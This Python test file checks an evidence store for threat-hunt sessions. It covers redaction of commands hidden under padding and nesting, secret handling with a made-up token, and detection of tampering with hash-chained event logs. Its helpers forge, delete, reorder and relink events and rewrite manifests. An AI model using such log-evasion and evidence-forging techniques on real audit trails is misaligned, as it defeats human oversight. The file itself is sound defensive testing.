        {"x": among([{"a " * 750: i} for i in range(700)], 1, "a " * 750 + COMMAND + " a" * 750)},
        {"cmd": COMMAND, "x": 1 << 16_000, 1 << 16_000: "x"},
        {"cmd": COMMAND, "x": 1 << 6_000_000},
        {"cmd": COMMAND, "x": NOW, NOW.date(): "x"},
        {"cmd": COMMAND.encode()},
        {"cmd": {COMMAND}},
        {(COMMAND, 1): "x"},
    ],
    ids=[
        "after",
        "before",
        "around",
        "long after",
        "long before",
        "between texts",
        "between lists",
        "end of a list",
        "start of a list",
        "end of a table",
        "under a long key",
        "long keys",
        "not a number",
        "long among arguments",
        "long at the start",
        "long at the end",
        "equal keys",
        "keys equal once written",
        "integer over a float",
        "nested after empty lists",
        "nested after a long list",
        "repeated at many levels",
        "padded at many levels",
        "among references to itself",
        "among more references to itself",
        "among references to a text",
        "among references to a list",
        "among references to a key",
        "long integer",
        "huge integer",
        "dates",
        "bytes",
        "set",
        "compound key",
    ],
)
def test_padding_does_not_hide_a_command(
    tmp_path: Path, payload: dict[str, object], request: pytest.FixtureRequest
) -> None:
    """The command is kept, or a note of the normalizer says where it was cut.

    These inputs reached the redactor whole in M1-A; it kept the command by folding, flattening and
    sharing room. Now the normalizer bounds them first, and never cuts in silence.
    """
    store = open_store(tmp_path)
    observe(store, "agent", "exec", payload)
    store.seal()
    event = read(event_path(tmp_path / ID, 1))
    assert event["type"] == "exec"
    assert validate_event(event["payload"]) == []
    cut = CUT_BY_THE_NORMALIZER.get(request.node.callspec.id)
    if cut is None:
        # Parsed, as a reader does: of two equal keys, only the last one is seen.
        assert COMMAND in json.dumps(event["payload"])
    else:
        assert any(note.startswith(cut) for note in event["payload"]["limits_hit"])
    assert verify_evidence(tmp_path / ID) == []


# Where the normalizer cuts the command of the cases above, and the note that says so.
CUT_BY_THE_NORMALIZER = {
    "before": "text_truncated: fields['cmd']",
    "around": "text_truncated: fields['cmd']",
    "long before": "text_truncated: fields['cmd']",
    "end of a list": "items: fields['cmd']",
    "long at the end": "items: fields['cmd']",
    "end of a table": "items: fields",
    "under a long key": "key_too_long: fields",
    "nested after empty lists": "depth: fields['x']",
    "nested after a long list": "depth: fields['x']",
    "repeated at many levels": "depth: fields['x']",
    "padded at many levels": "event_size: fields['x']",
    "among references to a text": "event_size: fields['x']",
    "among references to a list": "event_size: fields['x']",
    "bytes": "unsupported_type: fields['cmd']",
    "set": "unsupported_type: fields['cmd']",
    "compound key": "non_str_key: fields",
}


@pytest.mark.parametrize(
    "payload",
    [
        {"cmd": COMMAND + PADDING * 12},
        {"a": PADDING * 8, "cmd": COMMAND, "z": PADDING * 8},
        {"cmd": ["x"] * 300_000 + [COMMAND]},
        {**{f"k{i}": i for i in range(300_000)}, "cmd": COMMAND},
        {"x" * 2_100_000: COMMAND},
        {"x": nested(32, [[] for _ in range(333_400)] + [{"cmd": COMMAND}])},
        {"x": padded(1, padded(1, {"cmd": COMMAND}, "x" * 1_000_000 + "a"), "x" * 1_000_001)},
        {"cmd": COMMAND, "x": 1 << 8_000_000},
    ],
    ids=[
        "long text",
        "between texts",
        "long list",
        "long table",
        "long key",
        "nested after a long list",
        "padded at many levels",
        "huge integer",
    ],
)
def test_padding_over_the_limit_leaves_a_note_that_says_so(
    tmp_path: Path, payload: dict[str, object]
) -> None:
    """In M1-A the whole input became one note. Now the normalizer keeps what fits of it, and its
    notes say what was cut."""
    store = open_store(tmp_path)
    observe(store, "agent", "exec", payload)
    store.seal()
    stored = read(event_path(tmp_path / ID, 1))["payload"]
    assert validate_event(stored) == []
    assert stored["limits_hit"]
    assert verify_evidence(tmp_path / ID) == []


@pytest.mark.parametrize("levels", [10, 100, 900, 5_000, 20_000])
@pytest.mark.parametrize("wrap", [lambda x: [x], lambda x: {"a": x}, lambda x: {"a": [x, 1]}])
def test_nesting_does_not_hide_a_command(
    tmp_path: Path, wrap: Callable[[object], object], levels: int
) -> None:
    value: object = {"cmd": COMMAND, "password": SECRET}
    for _ in range(levels):
        value = wrap(value)
    store = open_store(tmp_path)
    observe(store, "agent", "exec", {"x": value})
    store.seal()
    stored = event_path(tmp_path / ID, 1).read_text()
    # Below the depth that the normalizer keeps, the command is cut, and a note says where.
    assert COMMAND in stored or "depth: fields['x']" in stored
    assert SECRET not in stored
    assert verify_evidence(tmp_path / ID) == []


@pytest.mark.parametrize(("text", "stored"), ODD_TEXT)
def test_an_odd_detail_does_not_erase_a_transition(tmp_path: Path, text: Any, stored: str) -> None:
    session = open_hunt(tmp_path)
    propose(session)
    session.apply(Event.REJECT, actor="ana", detail=text)
    assert last_event(tmp_path, session)["payload"] == {
        "from": "proposal",
        "event": "reject",
        "to": "observing",
        "actor": "ana",
        "detail": stored,
    }
    engine = EngineDriver(session, actor="ana")
    engine.apply(Event.PROPOSE)
    engine.apply(Event.AUTHORIZE)
    session.apply(Event.ABORT, actor=text, detail=text)
    payload = last_event(tmp_path, session)["payload"]
    assert payload["unverified_action"] is True
    assert payload["actor"] == ("unknown" if stored == "[not text]" else stored)
    assert payload["detail"] == stored
    folder = tmp_path / session.info.session_id
    assert verify_evidence(folder, expected_manifest_sha256=session.manifest_sha256) == []


@pytest.mark.parametrize(("text", "stored"), ODD_TEXT)
def test_an_odd_detail_does_not_erase_an_abort_in_the_middle_of_a_write(
    tmp_path: Path, text: Any, stored: str
) -> None:
    class Interrupted(EvidenceStore):
        def append(self, *args: Any) -> str:
            if args[1] == "log":
                session.apply(Event.ABORT, actor="ana", detail=text)
            return super().append(*args)

    session = HuntSession(
        SCOPE,
        timedelta(hours=1),
        opened_by="ana",
        open_recorder=lambda info: Interrupted(tmp_path, info),
        policy=TEST_POLICY,
    )
    session.record("process", "log", {})
    payload = last_event(tmp_path, session)["payload"]
    assert (payload["event"], payload["detail"]) == ("abort", stored)


@pytest.mark.parametrize(("text", "stored"), ODD_TEXT)
def test_an_odd_detail_does_not_erase_a_rejection(tmp_path: Path, text: Any, stored: str) -> None:
    session = open_hunt(tmp_path)
    with pytest.raises(TransitionRejected):
        session.apply(Event.AUTHORIZE, actor="ana", detail=text)
    event = last_event(tmp_path, session)
    assert event["type"] == "transition_rejected"
    assert event["payload"]["actor"] == "ana"
    assert event["payload"]["detail"] == stored


@pytest.mark.parametrize(("text", "stored"), ODD_TEXT)
def test_unavailable_is_always_recorded(tmp_path: Path, text: Any, stored: str) -> None:
    session = open_hunt(tmp_path)
    for sensor, name in (("process", "process"), (text, stored)):
        session.record_unavailable(sensor, text)
        event = last_event(tmp_path, session)
        assert (event["source"], event["type"]) == ("sensors", "sensor_status")
        assert fields(event["payload"]) == {
            "sensor": name,
            "status": "UNAVAILABLE",
            "reason": stored,
        }


class Broken(str):
    def __len__(self) -> int:
        raise OSError


def test_unavailable_is_recorded_even_if_the_name_is_broken(tmp_path: Path) -> None:
    session = open_hunt(tmp_path)
    session.record_unavailable(Broken("falco"), Broken("timeout"))
    payload = fields(last_event(tmp_path, session)["payload"])
    assert payload == {"sensor": "falco", "status": "UNAVAILABLE", "reason": "timeout"}


@pytest.mark.parametrize("sensor", ["Falco", "eBPF-exec", "net/flows", "k8s audit", "session", ""])
def test_unavailable_is_recorded_whatever_the_sensor_is_called(tmp_path: Path, sensor: str) -> None:
    session = open_hunt(tmp_path)
    session.record_unavailable(sensor, "timeout")
    payload = fields(last_event(tmp_path, session)["payload"])
    assert payload == {"sensor": sensor, "status": "UNAVAILABLE", "reason": "timeout"}


@pytest.mark.parametrize("accepted", [True, False])
def test_a_long_actor_does_not_erase_an_extension(tmp_path: Path, accepted: bool) -> None:
    signers = []

    def verify_extension(
        info: SessionInfo, expiry: datetime, actor: str, approval: ApprovalRequest
    ) -> bool:
        signers.append(actor)
        return accepted

    session = open_hunt(tmp_path, verify_extension=verify_extension)
    if accepted:
        session.extend_ttl(timedelta(hours=1), actor=TOO_LONG, approval=REQUEST)
    else:
        with pytest.raises(ExtensionRejected):
            session.extend_ttl(timedelta(hours=1), actor=TOO_LONG, approval=REQUEST)
    event = last_event(tmp_path, session)
    assert event["type"] == ("ttl_extended" if accepted else "extension_rejected")
    assert event["payload"]["actor"] == "[too long]"
    assert signers == [TOO_LONG]  # the signature covers the real one


@pytest.mark.parametrize("actor", ["", " ", None, b"ana", 5])
def test_only_an_abort_accepts_an_odd_actor(tmp_path: Path, actor: Any) -> None:
    session = open_hunt(tmp_path)
    with pytest.raises(ValueError, match="actor"):
        session.apply(Event.PREPARE, actor=actor)
    with pytest.raises(ValueError, match="actor"):
        session.extend_ttl(timedelta(hours=1), actor=actor, approval=REQUEST)
    session.apply(Event.ABORT, actor=actor)
    assert last_event(tmp_path, session)["payload"]["actor"] == "unknown"


# --- Verification: one test per row of the table of what it detects ---

SEALED, SEALED_WITH_HASH, OPEN = "sealed", "sealed, hash kept outside", "open"
EVERY_CASE = [SEALED, SEALED_WITH_HASH, OPEN]


def make_evidence(root: Path, case: str) -> tuple[Path, str | None]:
    """A session with four events, and the manifest hash if someone kept it."""
    store = open_store(root, events=4)
    manifest = None if case == OPEN else store.seal()
    return root / ID, manifest if case == SEALED_WITH_HASH else None


def verify(folder: Path, manifest: str | None) -> list[str]:
    """Compare the manifest with its hash only if someone kept it."""
    if manifest is None:
        return verify_evidence(folder)
    return verify_evidence(folder, expected_manifest_sha256=manifest)


def edit(path: Path, **changes: object) -> None:
    content = {**read(path), **changes}
    path.write_text(json.dumps(content, sort_keys=True, separators=(",", ":")))


def forge_event(folder: Path, seq: int) -> None:
    """Write an event that is correctly linked to the one before it."""
    previous = event_path(folder, seq - 1)
    event_path(folder, seq).write_bytes(previous.read_bytes())
    edit(event_path(folder, seq), seq=seq, prev_hash=sha256(previous), payload={"forged": True})


def alter_middle(folder: Path) -> None:
    edit(event_path(folder, 2), payload={})


def delete_middle(folder: Path) -> None:
    event_path(folder, 2).unlink()


def insert_middle(folder: Path) -> None:
    event_path(folder, 4).rename(event_path(folder, 5))
    event_path(folder, 3).rename(event_path(folder, 4))
    forge_event(folder, 3)


def reorder_middle(folder: Path) -> None:
    second = event_path(folder, 2).read_bytes()
    event_path(folder, 2).write_bytes(event_path(folder, 3).read_bytes())
    event_path(folder, 3).write_bytes(second)


def alter_end(folder: Path) -> None:
    edit(event_path(folder, 4), payload={})


def truncate_end(folder: Path) -> None:
    event_path(folder, 4).unlink()


def append_end(folder: Path) -> None:
    forge_event(folder, 5)


def add_file(folder: Path) -> None:
    (folder / "notes.txt").write_text("x")


def add_event_like_file(folder: Path) -> None:
    (folder / "events" / "5.json").write_text("{}")


def add_directory(folder: Path) -> None:
    (folder / "events" / "000005.json").mkdir()


def relink_after_a_gap(folder: Path) -> None:
    event_path(folder, 2).unlink()
    event_path(folder, 3).unlink()
    edit(event_path(folder, 4), prev_hash=sha256(event_path(folder, 1)))
    if (folder / "manifest.json").exists():
        head = sha256(event_path(folder, 4))
        files = {
            name: sha256(folder / name)
            for name in ("session.json", "events/000001.json", "events/000004.json")
        }
        edit(folder / "manifest.json", chain_head=head, files=files)


def add_event_zero(folder: Path) -> None:
    event_path(folder, 0).write_bytes(event_path(folder, 1).read_bytes())
    edit(event_path(folder, 0), seq=0)


def swap_folder(folder: Path) -> None:
    sealed = (folder / "manifest.json").exists()
    store = open_store(folder.parent, OTHER_ID, events=4)
    if sealed:
        store.seal()
    folder.rename(folder.parent / "moved")
    (folder.parent / OTHER_ID).rename(folder)


@pytest.mark.parametrize("case", EVERY_CASE)
def test_untouched_evidence(tmp_path: Path, case: str) -> None:
    folder, manifest = make_evidence(tmp_path, case)
    expected = UNSEALED if case == OPEN else []
    assert verify(folder, manifest) == expected


@pytest.mark.parametrize("case", EVERY_CASE)
@pytest.mark.parametrize(
    "tamper",
    [
        alter_middle,
        delete_middle,
        insert_middle,
        reorder_middle,
        add_file,
        add_event_like_file,
        add_directory,
        relink_after_a_gap,
        add_event_zero,
        swap_folder,
    ],
)
def test_always_detected(tmp_path: Path, tamper: Callable[[Path], None], case: str) -> None:
    folder, manifest = make_evidence(tmp_path, case)
    tamper(folder)
    problems = verify(folder, manifest)
    assert [problem for problem in problems if problem not in UNSEALED]


@pytest.mark.parametrize("case", EVERY_CASE)
@pytest.mark.parametrize("tamper", [alter_end, truncate_end, append_end])
def test_changes_at_the_end_are_not_detected_while_open(
    tmp_path: Path, tamper: Callable[[Path], None], case: str
) -> None:
    folder, manifest = make_evidence(tmp_path, case)
    tamper(folder)
    problems = verify(folder, manifest)
    assert (problems == UNSEALED) if case == OPEN else problems


@pytest.mark.parametrize("case", EVERY_CASE)
@pytest.mark.parametrize("name", ["events", "events/000002.json", "session.json", ""])
def test_symbolic_links_are_detected(tmp_path: Path, name: str, case: str) -> None:
    folder, manifest = make_evidence(tmp_path / "root", case)
    original = tmp_path / "original"
    (folder / name).rename(original)
    try:
        (folder / name).symlink_to(original, target_is_directory=original.is_dir())
    except OSError as exc:
        pytest.skip(f"this system does not allow symbolic links: {exc}")
    problems = verify(folder, manifest)
    assert [problem for problem in problems if problem not in UNSEALED]


@pytest.mark.skipif(sys.platform != "win32", reason="only Windows has junctions")
def test_junctions_are_detected(tmp_path: Path) -> None:
    import _winapi

    folder, _ = make_evidence(tmp_path / "root", SEALED)
    original = tmp_path / "original"
    (folder / "events").rename(original)
    _winapi.CreateJunction(str(original), str(folder / "events"))
    assert verify_evidence(folder)


@pytest.mark.parametrize("case", [SEALED, SEALED_WITH_HASH])
def test_a_rewritten_manifest_is_only_detected_with_its_hash(tmp_path: Path, case: str) -> None:
    folder, manifest = make_evidence(tmp_path, case)
    alter_end(folder)
    head = sha256(event_path(folder, 4))
    files = read(folder / "manifest.json")["files"]
    edit(folder / "manifest.json", chain_head=head, files={**files, "events/000004.json": head})
    problems = verify(folder, manifest)
    assert problems if case == SEALED_WITH_HASH else problems == []


def test_forged_evidence_of_a_session_without_a_confirmed_seal_is_a_problem(tmp_path: Path) -> None:
    session = open_hunt(tmp_path)
    folder = tmp_path / session.info.session_id
    (folder / "manifest.partial").write_text("")  # makes the seal fail
    with pytest.raises(EvidenceError):
        session.apply(Event.ABORT, actor="ana")
    assert session.manifest_sha256 is None
    # Whoever can write there deletes the traces and seals it again.
    (folder / "manifest.partial").unlink()
    files = {name: sha256(folder / name) for name in ("session.json", "events/000001.json")}
    content = {
        "v": 1,
        "session_id": folder.name,
        "chain_head": files["events/000001.json"],
        "files": files,
    }
    (folder / "manifest.json").write_text("{}")
    edit(folder / "manifest.json", **content)
    assert verify_evidence(folder) == []  # nobody kept a hash: the documented limit
    assert verify_evidence(folder, expected_manifest_sha256=session.manifest_sha256) == [
        "manifest.json: its expected hash is None, the session has no confirmed seal"
    ]


@pytest.mark.parametrize("case", [SEALED, SEALED_WITH_HASH])
def test_without_its_manifest_a_session_is_unsealed(tmp_path: Path, case: str) -> None:
    folder, manifest = make_evidence(tmp_path, case)
    (folder / "manifest.json").unlink()
    assert verify(folder, manifest) == UNSEALED


@pytest.mark.parametrize("case", EVERY_CASE)
def test_a_deleted_folder_is_only_noticed_by_who_expects_it(tmp_path: Path, case: str) -> None:
    folder, manifest = make_evidence(tmp_path, case)
    open_store(tmp_path, OTHER_ID, events=1).seal()
    shutil.rmtree(folder)
    # Nothing in what is left shows that there was another session.
    assert [verify_evidence(path) for path in tmp_path.iterdir()] == [[]]
    if manifest:  # its holder knows which folder to ask for
        assert verify(folder, manifest)


# --- Verification never raises ---


def test_a_path_that_is_not_a_folder_is_a_problem(tmp_path: Path) -> None:
    (tmp_path / "file").write_text("x")
    for path in (tmp_path / "missing", tmp_path / "file", tmp_path, Path("a\0b")):
        assert verify_evidence(path)


@pytest.mark.parametrize("name", ["events/000002.json", "events/000004.json", "session.json"])
def test_a_truncated_file_is_a_problem(tmp_path: Path, name: str) -> None:
    folder, _ = make_evidence(tmp_path, OPEN)
    data = (folder / name).read_bytes()
    (folder / name).write_bytes(data[: len(data) // 2])
    assert any(name in problem for problem in verify_evidence(folder))


def test_a_missing_session_file_is_a_problem(tmp_path: Path) -> None:
    folder, _ = make_evidence(tmp_path, OPEN)
    (folder / "session.json").unlink()
    assert "session.json: missing" in verify_evidence(folder)


@pytest.mark.parametrize(
    "content", [b"", b"[]", b"\xff", b"[" * 100_000, b'{"files":[]}', b'{"files":{"a":[]}}']
)
def test_a_hostile_manifest_is_a_problem(tmp_path: Path, content: bytes) -> None:
    folder, _ = make_evidence(tmp_path, SEALED)
    (folder / "manifest.json").write_bytes(content)
    assert verify_evidence(folder)


@pytest.mark.parametrize("field", ["v", "session_id", "chain_head"])
def test_every_manifest_field_is_checked(tmp_path: Path, field: str) -> None:
    folder, _ = make_evidence(tmp_path, SEALED)
    edit(folder / "manifest.json", **{field: "x"})
    assert verify_evidence(folder)


def test_paths_in_the_manifest_are_not_opened(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    folder, _ = make_evidence(tmp_path, SEALED)
    outside = tmp_path / "outside.json"
    outside.write_text("{}")
    files = read(folder / "manifest.json")["files"]
    edit(folder / "manifest.json", files={**files, "../outside.json": sha256(outside)})
    opened: list[str] = []

    def spy(path: Path, mode: str) -> Any:
        opened.append(path.name)
        return open(path, mode)

    monkeypatch.setattr(evidence, "open", spy, raising=False)
    assert verify_evidence(folder) == ["manifest.json: damaged, or does not match the files"]
    assert "manifest.json" in opened and "outside.json" not in opened


def test_a_file_that_cannot_be_read_is_a_problem(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    folder, _ = make_evidence(tmp_path, SEALED)

    def deny(path: Path, mode: str) -> None:
        raise PermissionError("denied")

    monkeypatch.setattr(evidence, "open", deny, raising=False)
    assert verify_evidence(folder) == ["verification stopped: PermissionError: denied"]


def test_a_file_over_the_size_limit_is_a_problem(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    folder, _ = make_evidence(tmp_path, OPEN)
    monkeypatch.setattr(evidence, "_MAX_SIZE", 1000, raising=False)
    with event_path(folder, 4).open("ab") as file:
        file.write(b" " * 1000)  # still valid JSON
    assert any("events/000004.json" in problem for problem in verify_evidence(folder))


def test_an_endless_file_is_not_read_whole(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    folder, _ = make_evidence(tmp_path, SEALED)
    sizes: list[int | None] = []

    class Endless(io.BytesIO):
        def read(self, size: int | None = -1) -> bytes:
            sizes.append(size)
            return b" " * 2000 if size is None or size < 0 else b" " * size

    monkeypatch.setattr(evidence, "_MAX_SIZE", 1000, raising=False)
    monkeypatch.setattr(evidence, "open", lambda path, mode: Endless(), raising=False)
    problems = verify_evidence(folder)
    assert [problem for problem in problems if "damaged" in problem] == problems
    assert len(problems) == len(sizes) == 6
    assert all(size is not None and 0 < size < 2000 for size in sizes)


def test_a_relative_path_is_accepted(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    folder, _ = make_evidence(tmp_path, SEALED)
    monkeypatch.chdir(folder)
    assert verify_evidence(Path(os.curdir)) == []


# --- Chain head and verified prefix ---


def flip(path: Path, index: int = 5) -> None:
    data = bytearray(path.read_bytes())
    data[index] ^= 1
    path.write_bytes(bytes(data))


def test_the_chain_head_is_the_last_event_on_disk(tmp_path: Path) -> None:
    store = open_store(tmp_path)
    folder = tmp_path / ID
    assert store.chain_head() == (0, sha256(folder / "session.json"))
    assert evidence.chain_head(folder) == store.chain_head()
    store.append("sensor", "log", {})
    store.append("sensor", "log", {})
    assert store.chain_head() == (2, sha256(event_path(folder, 2)))
    assert evidence.chain_head(folder) == store.chain_head()
    store.seal()
    assert evidence.chain_head(folder) == (2, sha256(event_path(folder, 2)))


def test_the_chain_head_of_a_missing_folder_is_an_evidence_error(tmp_path: Path) -> None:
    with pytest.raises(EvidenceError):
        evidence.chain_head(tmp_path / ID)


def test_an_intact_prefix_gives_the_hash_of_its_last_event(tmp_path: Path) -> None:
    store = open_store(tmp_path, events=4)
    folder = tmp_path / ID
    assert store.verify_prefix(0) == sha256(folder / "session.json")
    for seq in range(1, 5):
        assert store.verify_prefix(seq) == sha256(event_path(folder, seq))
        assert evidence.verify_prefix(folder, seq) == sha256(event_path(folder, seq))
    store.seal()
    assert evidence.verify_prefix(folder, 2) == sha256(event_path(folder, 2))


def test_nothing_beyond_the_head_or_below_zero_is_a_prefix(tmp_path: Path) -> None:
    open_store(tmp_path, events=2)
    folder = tmp_path / ID
    assert evidence.verify_prefix(folder, 3) is None
    assert evidence.verify_prefix(folder, -1) is None
    assert evidence.verify_prefix(folder, True) is None  # a bool is not a number here
    assert evidence.verify_prefix(folder, "1") is None  # type: ignore[arg-type]


@pytest.mark.parametrize("changed", [0, 1, 2, 3])
def test_a_changed_file_up_to_the_checkpoint_is_not_intact(tmp_path: Path, changed: int) -> None:
    open_store(tmp_path, events=5)
    folder = tmp_path / ID
    target = folder / "session.json" if changed == 0 else event_path(folder, changed)
    original = evidence.verify_prefix(folder, 3)
    flip(target)
    after = evidence.verify_prefix(folder, 3)
    assert after != original
    if changed < 3:
        assert after is None  # the next file no longer follows it


def test_a_changed_checkpoint_event_does_not_give_the_signed_hash(tmp_path: Path) -> None:
    open_store(tmp_path, events=2)
    folder = tmp_path / ID
    signed = evidence.verify_prefix(folder, 2)
    event_path(folder, 2).write_bytes(event_path(folder, 2).read_bytes() + b" ")
    assert evidence.verify_prefix(folder, 2) != signed


def test_a_deleted_event_up_to_the_checkpoint_is_not_intact(tmp_path: Path) -> None:
    open_store(tmp_path, events=4)
    folder = tmp_path / ID
    event_path(folder, 3).unlink()
    assert evidence.verify_prefix(folder, 3) is None
    assert evidence.verify_prefix(folder, 2) is not None


def test_events_after_the_checkpoint_do_not_matter(tmp_path: Path) -> None:
    open_store(tmp_path, events=5)
    folder = tmp_path / ID
    before = evidence.verify_prefix(folder, 2)
    assert before is not None
    flip(event_path(folder, 4))
    event_path(folder, 5).write_bytes(b"\xff not json")
    event_path(folder, 3).unlink()
    assert evidence.verify_prefix(folder, 2) == before


@pytest.mark.parametrize(
    "damage",
    [
        lambda path: path.write_bytes(b"\xff\xfe not json"),
        lambda path: path.write_bytes(b"[1]"),
        lambda path: path.write_bytes(b"[" * 100_000),
        lambda path: path.unlink(),
        lambda path: (path.unlink(), path.mkdir()),
    ],
    ids=["garbled", "not-an-object", "too-deep", "missing", "a-directory"],
)
@pytest.mark.parametrize("name", ["session.json", "events/000002.json"])
def test_unreadable_files_are_not_a_prefix_and_raise_nothing(
    tmp_path: Path, name: str, damage: Callable[[Path], object]
) -> None:
    open_store(tmp_path, events=2)
    folder = tmp_path / ID
    damage(folder / name)
    assert evidence.verify_prefix(folder, 2) is None


def test_a_session_json_of_another_session_is_not_a_prefix(tmp_path: Path) -> None:
    open_store(tmp_path, events=1)
    folder = tmp_path / ID
    other = tmp_path / OTHER_ID
    shutil.copytree(folder, other)
    assert evidence.verify_prefix(other, 1) is None


def test_a_deleted_or_unreadable_folder_is_not_a_prefix_and_raises_nothing(
    tmp_path: Path,
) -> None:
    store = open_store(tmp_path, events=2)
    folder = tmp_path / ID
    shutil.rmtree(folder / "events")
    assert store.verify_prefix(2) is None
    assert evidence.verify_prefix(folder, 0) is None
    shutil.rmtree(folder)
    assert store.verify_prefix(0) is None
    assert evidence.verify_prefix(tmp_path / "nothing" / ID, 0) is None
    assert evidence.verify_prefix(Path("\0"), 0) is None


@pytest.mark.parametrize("name", ["", "events", "session.json", "events/000002.json"])
def test_links_are_not_a_prefix(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str) -> None:
    open_store(tmp_path, events=2)
    folder = tmp_path / ID
    assert evidence.verify_prefix(folder, 2) is not None
    real = evidence._is_link
    target = folder / name if name else folder
    monkeypatch.setattr(evidence, "_is_link", lambda path: path == target or real(path))
    assert evidence.verify_prefix(folder, 2) is None
    if name == "events/000002.json":
        assert evidence.verify_prefix(folder, 1) is not None  # the link is after the checkpoint


@pytest.mark.parametrize("error", [PermissionError("denied"), FileNotFoundError("gone")])
def test_a_file_that_goes_away_while_it_is_read_is_not_a_prefix(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, error: OSError
) -> None:
    open_store(tmp_path, events=2)
    folder = tmp_path / ID

    def failing(path: Path) -> tuple[str, dict[str, object]]:
        raise error

    monkeypatch.setattr(evidence, "_read", failing)
    assert evidence.verify_prefix(folder, 2) is None


@pytest.mark.parametrize("upto", [10**9, 10**12, 10**30])
def test_a_huge_checkpoint_is_not_a_prefix_and_costs_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, upto: int
) -> None:
    open_store(tmp_path, events=3)
    real, reads = evidence._read, []

    def counting(path: Path) -> tuple[str, dict[str, object]]:
        reads.append(path)
        return real(path)

    monkeypatch.setattr(evidence, "_read", counting)
    started = time.monotonic()
    assert evidence.verify_prefix(tmp_path / ID, upto) is None
    # Structural: the cost follows the files that exist (the session and 3 events), not ``upto``.
    assert len(reads) <= 4
    assert time.monotonic() - started < 10


def test_the_fake_recorder_rejects_a_bool_like_the_store() -> None:
    from tests.hunt_fakes import FakeRecorder

    fake = FakeRecorder()
    assert fake.verify_prefix(True) is None
    assert fake.verify_prefix(0) is not None


def test_a_token_that_the_normalizer_cuts_is_not_stored_in_part(tmp_path: Path) -> None:
    token = (
        "ghp"
        + "_"
        + "Z9y8X7w6V5u4T3s2R1q0P9o8N7m6L5k4J3i2H1g0"  # pragma: allowlist secret - made-up token
    )
    store = open_store(tmp_path)
    for number, kept in enumerate((1, len(token) // 2, len(token) - 1), start=1):
        stdout = "a" * (64 * 1024 - kept - 1) + " " + token + " tail"
        observe(store, "agent", "stdout", {"stdout": stdout, token: "b" * 70_000})
        raw = event_path(tmp_path / ID, number).read_text(encoding="ascii")
        pieces = {token[i : i + 4] for i in range(len(token) - 3)}
        assert [piece for piece in pieces if piece in raw] == []
